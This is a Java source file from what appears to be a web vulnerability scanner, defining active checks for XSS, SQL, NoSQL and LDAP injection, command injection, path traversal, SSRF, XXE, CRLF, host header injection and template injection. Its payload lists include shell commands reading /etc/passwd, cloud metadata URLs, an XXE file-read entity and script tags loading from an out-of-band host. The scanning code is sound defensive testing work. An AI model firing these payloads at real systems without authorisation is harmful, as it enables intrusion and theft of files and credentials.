package dev.sluice.app.scanner;

import dev.sluice.api.scanner.ScanIssue;
import dev.sluice.api.scanner.ScanIssue.Confidence;
import dev.sluice.api.scanner.ScanIssue.Severity;
import dev.sluice.core.msg.HttpRequest;
import dev.sluice.core.msg.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;
import java.util.UUID;

/** Built-in active scan checks. */
public final class ActiveChecks {
    private ActiveChecks() {}

    private static ScanIssue issue(String name, String detail, Severity sev, Confidence conf,
                                    String url, String remediation, String issueType) {
        return new ScanIssue(name, detail, sev, conf, url, null, List.of(), remediation, "", issueType);
    }

    private static String bodyStr(HttpResponse resp) {
        return new String(resp.bodyUnsafe(), StandardCharsets.UTF_8);
    }

    /** Reflected XSS detection via unique canary injection. */
    static final class ReflectedXss implements ActiveCheck {
        private static final String[] PAYLOADS = {
            "<script>alert(1)</script>",
            "\"><script>alert(1)</script>",
            "'><script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg/onload=alert(1)>",
            "javascript:alert(1)",
        };

        @Override
        public List<ScanIssue> check(HttpRequest baseReq, HttpResponse baseResp, String url,
                                      RequestInsertionPoint point, Scanner.RequestSender sender) {
            String canary = "sluice" + UUID.randomUUID().toString().substring(0, 8);
            HttpRequest probe = point.buildRequest(canary);
            HttpResponse probeResp = sender.send(probe);
            if (probeResp == null) return List.of();
            String probeBody = bodyStr(probeResp);
            if (!probeBody.contains(canary)) return List.of();

            for (String payload : PAYLOADS) {
                HttpRequest attack = point.buildRequest(payload);
                HttpResponse resp = sender.send(attack);
                if (resp == null) continue;
                String body = bodyStr(resp);
                if (body.contains(payload)) {
                    return List.of(issue("Reflected XSS",
                            "Input in parameter '" + point.name() + "' is reflected unencoded. "
                            + "Payload: " + payload,
                            Severity.HIGH, Confidence.CERTAIN, url,
                            "HTML-encode all user input before reflecting it in responses.",
                            "reflected-xss"));
                }
            }

            return List.of(issue("Input reflected in response",
                    "Parameter '" + point.name() + "' value is reflected in the response (canary: " + canary + "). "
                    + "Manual testing recommended for context-specific XSS.",
                    Severity.LOW, Confidence.TENTATIVE, url,
                    "Ensure proper output encoding for the reflection context.",
                    "input-reflected"));
        }
    }

    /** SQL injection via error-based and time-based detection. */
    static final class SqlInjection implements ActiveCheck {
        private static final String[] ERROR_PAYLOADS = {"'", "\"", "' OR '1'='1", "1 OR 1=1", "' UNION SELECT NULL--"};
        private static final String[] SQL_ERRORS = {
            "SQL syntax", "mysql_", "ORA-", "PG::SyntaxError", "SQLite3::",
            "Unclosed quotation mark", "SQLSTATE", "syntax error at or near",
            "Microsoft OLE DB Provider", "ODBC SQL Server Driver",
            "quoted string not properly terminated", "mysql_fetch"
        };
        private static final String[][] TIME_PAYLOADS = {
            {"' OR SLEEP(5)-- ", "mysql"},
            {"'; WAITFOR DELAY '0:0:5'-- ", "mssql"},
            {"' OR pg_sleep(5)-- ", "postgres"},
            {"' || (SELECT CASE WHEN (1=1) THEN randomblob(100000000) ELSE 1 END)-- ", "sqlite"},
            {"1; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END-- ", "postgres"},
        };
        private static final long TIME_THRESHOLD_MS = 4000;

        @Override
        public List<ScanIssue> check(HttpRequest baseReq, HttpResponse baseResp, String url,
                                      RequestInsertionPoint point, Scanner.RequestSender sender) {
            String baseBody = bodyStr(baseResp);
            for (String payload : ERROR_PAYLOADS) {
                HttpRequest attack = point.buildRequest(payload);
                HttpResponse resp = sender.send(attack);
                if (resp == null) continue;
                String body = bodyStr(resp);
                for (String err : SQL_ERRORS) {
                    if (body.toLowerCase().contains(err.toLowerCase()) && !baseBody.toLowerCase().contains(err.toLowerCase())) {
                        return List.of(issue("SQL injection (error-based)",
                                "Parameter '" + point.name() + "' triggers a database error. "
                                + "Payload: " + payload + ", Error indicator: " + err,
                                Severity.HIGH, Confidence.FIRM, url,
                                "Use parameterised queries and prepared statements.",
                                "sql-injection"));
                    }
                }
            }
            // Time-based blind detection
            long baselineStart = System.currentTimeMillis();
            sender.send(point.buildRequest(point.baseValue()));
            long baselineMs = System.currentTimeMillis() - baselineStart;

            for (String[] pair : TIME_PAYLOADS) {
                HttpRequest attack = point.buildRequest(pair[0]);
                long start = System.currentTimeMillis();
                HttpResponse resp = sender.send(attack);
                long elapsed = System.currentTimeMillis() - start;
                if (resp != null && elapsed > TIME_THRESHOLD_MS && elapsed > baselineMs * 3) {
                    return List.of(issue("SQL injection (time-based blind)",
                            "Parameter '" + point.name() + "' responds with a significant delay when injected with a time-delay payload. "
                            + "Payload: " + pair[0].trim() + " (target DB: " + pair[1] + "), "
                            + "Response time: " + elapsed + "ms vs baseline " + baselineMs + "ms.",
                            Severity.HIGH, Confidence.TENTATIVE, url,
                            "Use parameterised queries and prepared statements.",
                            "sql-injection-blind"));
                }
            }
            return List.of();
        }
    }

    /** OS command injection via time-based and error-based detection. */
    static final class CommandInjection implements ActiveCheck {
        private static final String[] PAYLOADS = {
            ";id", "|id", "`id`", "$(id)", ";cat /etc/passwd", "|cat /etc/passwd",
            "&& echo sluice_cmd_inject", "|| echo sluice_cmd_inject"
        };
        private static final String[] INDICATORS = {
            "uid=", "root:", "sluice_cmd_inject", "/bin/", "daemon:"
        };

        @Override
        public List<ScanIssue> check(HttpRequest baseReq, HttpResponse baseResp, String url,
                                      RequestInsertionPoint point, Scanner.RequestSender sender) {
            String baseBody = bodyStr(baseResp);
            for (String payload : PAYLOADS) {
                HttpRequest attack = point.buildRequest(point.baseValue() + payload);
                HttpResponse resp = sender.send(attack);
                if (resp == null) continue;
                String body = bodyStr(resp);
                for (String indicator : INDICATORS) {
                    if (body.contains(indicator) && !baseBody.contains(indicator)) {
                        return List.of(issue("OS command injection",
                                "Parameter '" + point.name() + "' appears vulnerable to command injection. "
                                + "Payload: " + payload + ", Indicator: " + indicator,
                                Severity.HIGH, Confidence.FIRM, url,
                                "Avoid passing user input to OS commands. Use safe APIs.",
                                "os-command-injection"));
                    }
                }
            }
            return List.of();
        }
    }

    /** Directory traversal / path traversal. */
    static final class PathTraversal implements ActiveCheck {
        private static final String[][] PAYLOADS = {
            {"../../../etc/passwd", "root:"},
            {"..\\..\\..\\windows\\win.ini", "[fonts]"},
            {"....//....//....//etc/passwd", "root:"},
            {"/etc/passwd", "root:"},
            {"..%2f..%2f..%2fetc%2fpasswd", "root:"},
        };

        @Override
        public List<ScanIssue> check(HttpRequest baseReq, HttpResponse baseResp, String url,
                                      RequestInsertionPoint point, Scanner.RequestSender sender) {
            String baseBody = bodyStr(baseResp);
            for (String[] pair : PAYLOADS) {
                HttpRequest attack = point.buildRequest(pair[0]);
                HttpResponse resp = sender.send(attack);
                if (resp == null) continue;
                String body = bodyStr(resp);
                if (body.contains(pair[1]) && !baseBody.contains(pair[1])) {
                    return List.of(issue("Path traversal",
                            "Parameter '" + point.name() + "' allows file path traversal. "
                            + "Payload: " + pair[0],
                            Severity.HIGH, Confidence.FIRM, url,
                            "Validate and sanitise file paths. Use allowlists for file access.",
                            "path-traversal"));
                }
            }
            return List.of();
        }
    }

    /** Open redirect detection. */
    static final class OpenRedirect implements ActiveCheck {
        private static final String[] PAYLOADS = {
            "https://evil.example.com",
            "//evil.example.com",
            "/\\evil.example.com",
            "https://evil.example.com/%2f..",
        };

        @Override
        public List<ScanIssue> check(HttpRequest baseReq, HttpResponse baseResp, String url,
                                      RequestInsertionPoint point, Scanner.RequestSender sender) {
            for (String payload : PAYLOADS) {
                HttpRequest attack = point.buildRequest(payload);
                HttpResponse resp = sender.send(attack);
                if (resp == null) continue;
                if (resp.status() >= 300 && resp.status() < 400) {
                    String location = resp.headers().first("Location").orElse("");
                    if (location.contains("evil.example.com")) {
                        return List.of(issue("Open redirect",
                                "Parameter '" + point.name() + "' redirects to an external domain. "
                                + "Payload: " + payload + ", Location: " + location,
                                Severity.MEDIUM, Confidence.CERTAIN, url,
                                "Validate redirect targets against an allowlist of trusted URLs.",
                                "open-redirect"));
                    }
                }
            }
            return List.of();
        }
    }

    /** Server-side request forgery detection via DNS/HTTP canary. */
    static final class ServerSideRequestForgery implements ActiveCheck {
        private static final String[] PAYLOADS = {
            "http://127.0.0.1",
            "http://localhost",
            "http://[::1]",
            "http://169.254.169.254/latest/meta-data/",
            "http://metadata.google.internal/computeMetadata/v1/",
        };
        private static final String[] INDICATORS = {
            "ami-id", "instance-id", "local-ipv4", "computeMetadata",
            "google", "metadata", "latest"
        };

        @Override
        public List<ScanIssue> check(HttpRequest baseReq, HttpResponse baseResp, String url,
                                      RequestInsertionPoint point, Scanner.RequestSender sender) {
            String baseBody = bodyStr(baseResp);
            for (String payload : PAYLOADS) {
                HttpRequest attack = point.buildRequest(payload);
                HttpResponse resp = sender.send(attack);
                if (resp == null) continue;
                String body = bodyStr(resp);
                if (resp.status() == 200 && body.length() != baseBody.length()) {
                    for (String indicator : INDICATORS) {
                        if (body.toLowerCase().contains(indicator) && !baseBody.toLowerCase().contains(indicator)) {
                            return List.of(issue("Server-side request forgery (SSRF)",
                                    "Parameter '" + point.name() + "' may fetch attacker-controlled URLs. "
                                    + "Payload: " + payload,
                                    Severity.HIGH, Confidence.FIRM, url,
                                    "Validate and restrict URLs to an allowlist. Block internal addresses.",
                                    "ssrf"));
                        }
                    }
                }
            }
            return List.of();
        }
    }

    /** XML External Entity injection. */
    static final class XxeInjection implements ActiveCheck {
        private static final String XXE_PAYLOAD =
                "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>"
                + "<root>&xxe;</root>";

        @Override
        public List<ScanIssue> check(HttpRequest baseReq, HttpResponse baseResp, String url,
                                      RequestInsertionPoint point, Scanner.RequestSender sender) {
            String ct = baseReq.headers().first("Content-Type").orElse("");
            if (!ct.contains("xml") && !ct.contains("text/xml") && !ct.contains("application/xml")) {
                return List.of();
            }
            HttpRequest attack = baseReq.withBody(XXE_PAYLOAD.getBytes(StandardCharsets.UTF_8));
            HttpResponse resp = sender.send(attack);
            if (resp == null) return List.of();
            String body = bodyStr(resp);
            if (body.contains("root:") && body.contains("/bin/")) {
                return List.of(issue("XML external entity injection (XXE)",
                        "The XML endpoint processes external entities, allowing file read.",
                        Severity.HIGH, Confidence.CERTAIN, url,
                        "Disable external entity processing in the XML parser.",
                        "xxe"));
            }
            return List.of();
        }
    }

    /** Blind XSS via Collaborator out-of-band interaction. */
    static final class BlindXss implements ActiveCheck {
        private final dev.sluice.app.collab.CollaboratorServer collaborator;

        BlindXss(dev.sluice.app.collab.CollaboratorServer collaborator) {
            this.collaborator = collaborator;
        }

        @Override
        public List<ScanIssue> check(HttpRequest baseReq, HttpResponse baseResp, String url,
                                      RequestInsertionPoint point, Scanner.RequestSender sender) {
            if (collaborator == null) return List.of();
            String collabPayload = collaborator.generatePayload();
            String idPrefix = collabPayload.substring(0, collabPayload.indexOf('.'));
            String[] xssPayloads = {
                "<script src=http://" + collabPayload + "/x></script>",
                "\"><img src=http://" + collabPayload + "/i>",
                "'><img src=http://" + collabPayload + "/i>",
                "<input onfocus=fetch('http://" + collabPayload + "/f') autofocus>",
            };
            for (String payload : xssPayloads) {
                HttpRequest attack = point.buildRequest(payload);
                sender.send(attack);
            }
            try { Thread.sleep(3000); } catch (InterruptedException ignored) { Thread.currentThread().interrupt(); }
            var hits = collaborator.pollInteractions(idPrefix);
            if (!hits.isEmpty()) {
                return List.of(issue("Blind XSS (out-of-band)",
                        "Parameter '" + point.name() + "' triggered an out-of-band interaction via Collaborator (" + collabPayload + "). "
                        + "Interaction type: " + hits.get(0).type() + " from " + hits.get(0).clientIp() + ". "
                        + "This indicates stored/blind XSS where the payload is rendered in a different context.",
                        Severity.HIGH, Confidence.FIRM, url,
                        "HTML-encode all stored user input. Use Content-Security-Policy to restrict script sources.",
                        "blind-xss"));
            }
            return List.of();
        }
    }

    /** Blind SSRF via Collaborator out-of-band interaction. */
    static final class BlindSsrf implements ActiveCheck {
        private final dev.sluice.app.collab.CollaboratorServer collaborator;

        BlindSsrf(dev.sluice.app.collab.CollaboratorServer collaborator) {
            this.collaborator = collaborator;
        }

        @Override
        public List<ScanIssue> check(HttpRequest baseReq, HttpResponse baseResp, String url,
                                      RequestInsertionPoint point, Scanner.RequestSender sender) {
            if (collaborator == null) return List.of();
            String collabPayload = collaborator.generatePayload();
            String idPrefix = collabPayload.substring(0, collabPayload.indexOf('.'));
            String[] ssrfPayloads = {
                "http://" + collabPayload,
                "https://" + collabPayload,
                "http://" + collabPayload + "/api",
            };
            for (String payload : ssrfPayloads) {
                HttpRequest attack = point.buildRequest(payload);
                sender.send(attack);
            }
            try { Thread.sleep(3000); } catch (InterruptedException ignored) { Thread.currentThread().interrupt(); }
            var hits = collaborator.pollInteractions(idPrefix);
            if (!hits.isEmpty()) {
                return List.of(issue("Blind SSRF (out-of-band)",
                        "Parameter '" + point.name() + "' triggered an out-of-band interaction via Collaborator (" + collabPayload + "). "
                        + "Interaction type: " + hits.get(0).type() + " from " + hits.get(0).clientIp() + ". "
                        + "The server made an HTTP/DNS request to an attacker-controlled domain.",
                        Severity.HIGH, Confidence.FIRM, url,
                        "Validate and restrict URLs to an allowlist. Block requests to internal and attacker-controlled domains.",
                        "blind-ssrf"));
            }
            return List.of();
        }
    }

    /** CRLF / HTTP header injection. */
    static final class CrlfInjection implements ActiveCheck {
        private static final String[] PAYLOADS = {
            "%0d%0aInjected-Header:%20true",
            "\r\nInjected-Header: true",
            "%0aInjected-Header:%20true",
            "%0d%0aSet-Cookie:%20evil=1",
        };

        @Override
        public List<ScanIssue> check(HttpRequest baseReq, HttpResponse baseResp, String url,
                                      RequestInsertionPoint point, Scanner.RequestSender sender) {
            for (String payload : PAYLOADS) {
                HttpRequest attack = point.buildRequest(point.baseValue() + payload);
                HttpResponse resp = sender.send(attack);
                if (resp == null) continue;
                if (resp.headers().first("Injected-Header").isPresent()
                        || resp.headers().first("Set-Cookie").orElse("").contains("evil=1")) {
                    return List.of(issue("CRLF injection / HTTP response splitting",
                            "Parameter '" + point.name() + "' allows injection of HTTP headers via CRLF characters. "
                            + "Payload: " + payload,
                            Severity.MEDIUM, Confidence.CERTAIN, url,
                            "Strip or reject CR and LF characters in user input before including it in HTTP headers.",
                            "crlf-injection"));
                }
                String body = bodyStr(resp);
                if (body.contains("Injected-Header: true") || body.contains("Set-Cookie: evil=1")) {
                    return List.of(issue("CRLF injection / HTTP response splitting",
                            "Parameter '" + point.name() + "' injects header-like content into the response body via CRLF. "
                            + "Payload: " + payload,
                            Severity.MEDIUM, Confidence.FIRM, url,
                            "Strip or reject CR and LF characters in user input.",
                            "crlf-injection"));
                }
            }
            return List.of();
        }
    }

    /** NoSQL injection (MongoDB-style). */
    static final class NoSqlInjection implements ActiveCheck {
        private static final String[] PAYLOADS = {
            "{\"$gt\":\"\"}",
            "[$ne]=1",
            "true, $where: '1 == 1'",
            "{\"$ne\":null}",
            "{\"$regex\":\".*\"}",
            "';return true;var a='",
        };
        private static final String[] NOSQL_ERRORS = {
            "MongoError", "mongo", "BSON", "BSONObj", "mongod", "MongooseError",
            "bson_type", "Cannot apply $", "unknown operator", "bad query",
        };

        @Override
        public List<ScanIssue> check(HttpRequest baseReq, HttpResponse baseResp, String url,
                                      RequestInsertionPoint point, Scanner.RequestSender sender) {
            String baseBody = bodyStr(baseResp);
            int baseLen = baseBody.length();
            int baseStatus = baseResp.status();

            for (String payload : PAYLOADS) {
                HttpRequest attack = point.buildRequest(payload);
                HttpResponse resp = sender.send(attack);
                if (resp == null) continue;
                String body = bodyStr(resp);

                for (String err : NOSQL_ERRORS) {
                    if (body.toLowerCase().contains(err.toLowerCase()) && !baseBody.toLowerCase().contains(err.toLowerCase())) {
                        return List.of(issue("NoSQL injection (error-based)",
                                "Parameter '" + point.name() + "' triggers a NoSQL/MongoDB error. "
                                + "Payload: " + payload + ", Error indicator: " + err,
                                Severity.HIGH, Confidence.FIRM, url,
                                "Sanitize user input and use parameterized queries for NoSQL databases.",
                                "nosql-injection"));
                    }
                }

                if (resp.status() != baseStatus || Math.abs(body.length() - baseLen) > baseLen * 0.3) {
                    if (payload.contains("$gt") || payload.contains("$ne") || payload.contains("$regex")) {
                        return List.of(issue("NoSQL injection (behavioral)",
                                "Parameter '" + point.name() + "' shows different behavior with NoSQL operator payload. "
                                + "Payload: " + payload + ", Status: " + resp.status() + " (was " + baseStatus + "), "
                                + "Length: " + body.length() + " (was " + baseLen + ")",
                                Severity.HIGH, Confidence.TENTATIVE, url,
                                "Sanitize user input and avoid passing raw input to NoSQL query operators.",
                                "nosql-injection"));
                    }
                }
            }
            return List.of();
        }
    }

    /** LDAP injection detection. */
    static final class LdapInjection implements ActiveCheck {
        private static final String[] PAYLOADS = {
            "*)(objectClass=*",
            ")(cn=*))(|(cn=*",
            "*()|&'",
            "*)(uid=*))(|(uid=*",
            "admin)(&)",
        };
        private static final String[] LDAP_ERRORS = {
            "LDAP", "ldap_", "LdapErr", "NamingException", "InvalidNameException",
            "javax.naming", "Bad search filter", "Protocol error",
            "Invalid DN", "search filter", "DSID-",
        };

        @Override
        public List<ScanIssue> check(HttpRequest baseReq, HttpResponse baseResp, String url,
                                      RequestInsertionPoint point, Scanner.RequestSender sender) {
            String baseBody = bodyStr(baseResp);
            for (String payload : PAYLOADS) {
                HttpRequest attack = point.buildRequest(payload);
                HttpResponse resp = sender.send(attack);
                if (resp == null) continue;
                String body = bodyStr(resp);
                for (String err : LDAP_ERRORS) {
                    if (body.contains(err) && !baseBody.contains(err)) {
                        return List.of(issue("LDAP injection",
                                "Parameter '" + point.name() + "' triggers an LDAP error. "
                                + "Payload: " + payload + ", Error indicator: " + err,
                                Severity.HIGH, Confidence.FIRM, url,
                                "Escape LDAP special characters in user input. Use parameterized LDAP queries.",
                                "ldap-injection"));
                    }
                }
            }
            return List.of();
        }
    }

    /** Insecure deserialization marker detection. */
    static final class InsecureDeserialization implements ActiveCheck {
        private static final String[][] MARKERS = {
            {"aced0005", "Java serialized object"},
            {"rO0ABQ", "Java serialized object (Base64)"},
            {"O:4:", "PHP serialized object"},
            {"AAEAAAD", ".NET serialized object"},
        };

        @Override
        public List<ScanIssue> check(HttpRequest baseReq, HttpResponse baseResp, String url,
                                      RequestInsertionPoint point, Scanner.RequestSender sender) {
            String body = bodyStr(baseResp);
            List<ScanIssue> issues = new ArrayList<>();
            for (String[] marker : MARKERS) {
                if (body.contains(marker[0])) {
                    issues.add(issue("Insecure deserialization marker detected",
                            "The response contains a serialization marker (" + marker[1] + "): " + marker[0] + ". "
                            + "If user-controlled data is deserialized, this may allow remote code execution.",
                            Severity.HIGH, Confidence.TENTATIVE, url,
                            "Avoid deserializing untrusted data. Use allowlists for deserialized classes.",
                            "insecure-deserialization"));
                }
            }

            String ct = baseResp.headers().first("Content-Type").orElse("");
            if (ct.contains("java-serialized") || ct.contains("x-java-serialized")) {
                issues.add(issue("Java serialization endpoint detected",
                        "Content-Type indicates Java serialization: " + ct,
                        Severity.MEDIUM, Confidence.CERTAIN, url,
                        "Replace Java serialization with a safer format such as JSON.",
                        "insecure-deserialization"));
            }
            return issues;
        }
    }

    /** Host header injection / cache poisoning. */
    static final class HeaderInjection implements ActiveCheck {
        @Override
        public List<ScanIssue> check(HttpRequest baseReq, HttpResponse baseResp, String url,
                                      RequestInsertionPoint point, Scanner.RequestSender sender) {
            if (point.type() != dev.sluice.api.scanner.InsertionPoint.Type.HEADER
                    && point.type() != dev.sluice.api.scanner.InsertionPoint.Type.URL_PARAMETER) {
                return List.of();
            }

            String canary = "injected-host-sluice.example.com";

            HttpRequest hostAttack = baseReq.withHeaders(baseReq.headers().set("Host", canary));
            HttpResponse hostResp = sender.send(hostAttack);
            if (hostResp != null) {
                String body = bodyStr(hostResp);
                String baseBody = bodyStr(baseResp);
                if (body.contains(canary) && !baseBody.contains(canary)) {
                    return List.of(issue("Host header injection",
                            "The application reflects the Host header in the response. "
                            + "Injected host: " + canary + ". This may enable cache poisoning or password reset poisoning.",
                            Severity.MEDIUM, Confidence.FIRM, url,
                            "Validate the Host header against a whitelist of expected values.",
                            "host-header-injection"));
                }
                String location = hostResp.headers().first("Location").orElse("");
                if (location.contains(canary)) {
                    return List.of(issue("Host header injection in redirect",
                            "The application uses the Host header in redirect Location: " + location,
                            Severity.MEDIUM, Confidence.CERTAIN, url,
                            "Do not use the Host header to construct redirect URLs.",
                            "host-header-injection"));
                }
            }

            HttpRequest xfhAttack = baseReq.withHeaders(
                    baseReq.headers().set("X-Forwarded-Host", canary));
            HttpResponse xfhResp = sender.send(xfhAttack);
            if (xfhResp != null) {
                String body = bodyStr(xfhResp);
                String baseBody = bodyStr(baseResp);
                if (body.contains(canary) && !baseBody.contains(canary)) {
                    return List.of(issue("X-Forwarded-Host header injection",
                            "The application trusts the X-Forwarded-Host header and reflects it in the response.",
                            Severity.MEDIUM, Confidence.FIRM, url,
                            "Ignore X-Forwarded-Host unless behind a trusted reverse proxy.",
                            "host-header-injection"));
                }
            }

            return List.of();
        }
    }

    /** Server-side template injection detection. */
    static final class SstiDetection implements ActiveCheck {
        private static final String[][] PAYLOADS = {
            {"{{7*7}}", "49"},
            {"${7*7}", "49"},
            {"<%= 7*7 %>", "49"},
            {"#{7*7}", "49"},
            {"{{7*'7'}}", "7777777"},
        };

        @Override
        public List<ScanIssue> check(HttpRequest baseReq, HttpResponse baseResp, String url,
                                      RequestInsertionPoint point, Scanner.RequestSender sender) {
            String baseBody = bodyStr(baseResp);
            for (String[] pair : PAYLOADS) {
                HttpRequest attack = point.buildRequest(pair[0]);
                HttpResponse resp = sender.send(attack);
                if (resp == null) continue;
                String body = bodyStr(resp);
                if (body.contains(pair[1]) && !baseBody.contains(pair[1])) {
                    return List.of(issue("Server-side template injection (SSTI)",
                            "Parameter '" + point.name() + "' evaluates template expressions. "
                            + "Payload: " + pair[0] + " produced: " + pair[1],
                            Severity.HIGH, Confidence.FIRM, url,
                            "Do not pass user input directly into template engines.",
                            "ssti"));
                }
            }
            return List.of();
        }
    }
}
